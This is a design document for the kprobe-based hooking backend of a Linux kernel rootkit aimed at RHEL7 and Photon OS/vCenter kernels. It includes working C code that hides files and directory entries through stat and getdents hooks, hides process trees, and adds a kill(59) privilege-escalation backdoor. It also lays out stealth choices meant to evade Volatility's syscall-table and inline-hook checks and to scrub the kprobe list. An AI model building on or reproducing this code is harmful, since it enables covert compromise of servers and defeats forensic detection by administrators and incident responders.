# Kprobe Hook Backend — Pre-4.17 Kernel Support

## Target Kernels
- 3.10.0-1160.25.1.el7.x86_64 (RHEL/CentOS 7)
- 4.4.228-1.ph1 (Photon OS / vCenter appliance)

## Problem
Kernel 4.17 introduced `__x64_sys_*` syscall wrappers that take `const struct pt_regs *`. Our ftrace IPMODIFY hooks rely on these wrappers. On pre-4.17 kernels:
- `__x64_sys_*` symbols don't exist
- `FTRACE_OPS_FL_IPMODIFY` may not be available (pre-3.19)
- Syscall functions take direct arguments, not pt_regs

## Chosen Technique: kprobe pre_handler IP-redirect + kretprobe

### Rationale (vs alternatives)

| Technique | Stealth | Compat | Chosen? |
|---|---|---|---|
| **kprobe IP-redirect** | A (INT3 not in Volatility check list) | 3.10+, 4.4+ | ✅ |
| sys_call_table patch | D (Volatility linux_check_syscall) | all | ❌ |
| Inline JMP hook | C (Volatility linux_check_inline_kernel: 0xE9) | all | ❌ |
| kpatch/livepatch | C (ftrace JMP detectable) | RHEL7 only | ❌ |
| VFS ops patching | C (pointer validation) | fragile | ❌ |

### Detection Surface
- `sys_call_table` entries: **unchanged** → evades `linux_check_syscall`
- Function prologue bytes: **0xCC (INT3)** → not in `linux_check_inline_kernel` scan list (it checks 0xE9, 0xE8, 0xFF25, 0xFF15)
- `/sys/kernel/debug/kprobes/list`: **visible** → must filter via `clear_taint_dmesg.c` (already done for `copy_mc_to_kernel`)

## Implementation Design

### Architecture
```c
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
  // ftrace IPMODIFY backend (existing)
  #include "ftrace_helper.h"
#else
  // kprobe backend (new)
  #include "kprobe_helper.h"
#endif
```

### Two hook styles

**Style 1: kprobe pre_handler IP-redirect** (for blocking syscalls)
Used when we need to return -ENOENT/-EBADF before the original runs.

```c
static int hook_sys_newstat_pre(struct kprobe *p, struct pt_regs *regs)
{
    if (this_cpu_read(kp_stat_active))
        return 0;  // reentrancy guard
    
    char __user *filename = (char __user *)regs->di;  // direct arg
    if (should_hide_path_user(filename)) {
        regs->ip = (unsigned long)fake_return_enoent;
        my_reset_current_kprobe();
        preempt_enable_no_resched();
        return 1;  // skip single-step
    }
    return 0;
}

static void dummy_post(struct kprobe *p, struct pt_regs *regs,
                       unsigned long flags) {}

static struct kprobe stat_kp = {
    .symbol_name  = "sys_newstat",
    .pre_handler  = hook_sys_newstat_pre,
    .post_handler = dummy_post,  // REQUIRED: suppress OPTPROBES
};
```

**Style 2: kretprobe** (for filtering return buffers)
Used for getdents buffer filtering, read buffer scrubbing.

```c
static int entry_getdents(struct kretprobe_instance *ri, struct pt_regs *regs)
{
    struct getdents_data *d = (void *)ri->data;
    d->fd = (unsigned int)regs->di;
    d->dirent = (void __user *)regs->si;
    return 0;
}

static int ret_getdents(struct kretprobe_instance *ri, struct pt_regs *regs)
{
    long ret = regs->ax;
    if (ret > 0) {
        ret = filter_dirent_buffer(...);
        regs->ax = ret;  // modification takes effect
    }
    return 0;
}
```

### Mandatory safeguards

1. **`post_handler = dummy_post`** on ALL kprobes — prevents OPTPROBES upgrade (CONFIG_OPTPROBES=y default on RHEL7/Photon). Without this, optimized probe ignores regs->ip changes.

2. **`reset_current_kprobe()`** — must clear the per-CPU `current_kprobe` pointer. Not exported; resolve via kallsyms:
```c
static unsigned long ck_percpu_base;  // kallsyms_lookup_name("current_kprobe")
static void my_reset_current_kprobe(void) {
    struct kprobe **p = (struct kprobe **)(
        ck_percpu_base + __per_cpu_offset[smp_processor_id()]);
    WRITE_ONCE(*p, NULL);
}
```

3. **`preempt_enable_no_resched()`** — balance kprobe_int3_handler's preempt_disable().

4. **Per-CPU reentrancy guard** — when our hook calls the original function (e.g. for passthrough), the INT3 fires again:
```c
static DEFINE_PER_CPU(int, kp_stat_active);
// In pre_handler: if (this_cpu_read(kp_stat_active)) return 0;
// In hook impl: this_cpu_write(kp_stat_active, 1); ... call orig ... this_cpu_write(kp_stat_active, 0);
```

### RHEL7 glibc 2.17 caveat
`readdir()` → `sys_getdents` (syscall 78), NOT `sys_getdents64` (217). Must hook BOTH:
- `sys_getdents` (old 32-bit dirent format)
- `sys_getdents64` (64-bit dirent format, used by newer glibc and static binaries)

### Arg access adapter
```c
// On >=4.17: __x64_sys_stat(const struct pt_regs *regs)
//   regs->di = pointer to INNER pt_regs
//   filename = ((struct pt_regs *)regs->di)->di
// On <4.17: sys_newstat(const char __user *filename, ...)
//   regs->di = filename directly

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
#define NCH_SYSCALL_ARG1(regs) (((struct pt_regs *)(regs)->di)->di)
#define NCH_SYSCALL_ARG2(regs) (((struct pt_regs *)(regs)->di)->si)
#else
#define NCH_SYSCALL_ARG1(regs) ((regs)->di)
#define NCH_SYSCALL_ARG2(regs) ((regs)->si)
#endif
```

5. **`read_trylock` instead of `read_lock` on sleeping/long-held rwlocks** — the pre_handler runs in INT3 with `IF=0` (IRQs disabled). Calling `read_lock(rwlock_t *)` is legal only if the writer side never needs an IPI from this CPU while holding the lock. `tasklist_lock` write-holders (fork, exit, exec) regularly issue TLB-shootdown/smp_call_function IPIs during their critical section. With IF=0, this CPU can never ACK the IPI → cross-CPU deadlock: no Oops, no serial output, entire guest freezes. **Live-verified on 3.10/4.4 (TCG 2-vCPU): kill-59 triggered hide_process_tree → read_lock(tasklist) → guest frozen 3/3 runs.** Fix: use `read_trylock`; on failure, skip the best-effort walk.
```c
#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
    /* INT3: IF=0 — blocking read_lock can IPI-deadlock cross-CPU. */
    if (sd_tasklist_lock && !read_trylock(sd_tasklist_lock))
        return;   /* best-effort: caller's pid already hidden above */
    // ... walk ...
    if (sd_tasklist_lock) read_unlock(sd_tasklist_lock);
#else
    /* ftrace: IRQs on — blocking read_lock is safe. */
    if (sd_tasklist_lock) read_lock(sd_tasklist_lock);
    // ... walk ...
    if (sd_tasklist_lock) read_unlock(sd_tasklist_lock);
#endif
```

6. **`NCH_HIDE_ZERO` to suppress the original, NOT `return 0`** for ACTION hooks that must prevent signal delivery — `return 0` from a kprobe pre_handler means *run the original instruction*. For a kill(59) privesc hook this delivers the real SIGRTMIN+25 (default: terminate) to the calling process mid-flight. Use `NCH_HIDE_ZERO` → trampoline redirects `regs->ip` to `nch_skip_zero`, original skipped, syscall returns 0. The ≥4.17 ftrace contract achieves the same by simply not calling `orig_kill`. **Live-verified: returning 0 from hook_kill_kp produced empty `FAIL: privesc:` on every 3.10/4.4 C9 run; NCH_HIDE_ZERO fixed it.**

## References
- Kernel source: `arch/x86/kernel/kprobes/core.c` kprobe_handler() / kprobe_int3_handler()
- Kernel source: `arch/x86/kernel/kprobes/opt.c` optimized_callback() — proves OPTPROBES ignores return value
- Masami Hiramatsu (kprobes maintainer), LKML Oct 2013 — canonical pattern for IP-redirect
- Kernel docs: `Documentation/trace/kprobes.rst` — "if you change the instruction pointer... you must return !0"
- Volatility: `volatility/plugins/linux/check_syscall.py` — reads sys_call_table, checks addr vs System.map
- Volatility: `volatility/plugins/linux/check_inline_kernel.py` — disassembles 4 instructions, flags JMP/CALL/RET (NOT INT3)
- Empirical: kretprobe on sys_getdents64 fires 0 times under `ls` on CentOS 7 (glibc 2.17 uses syscall 78)
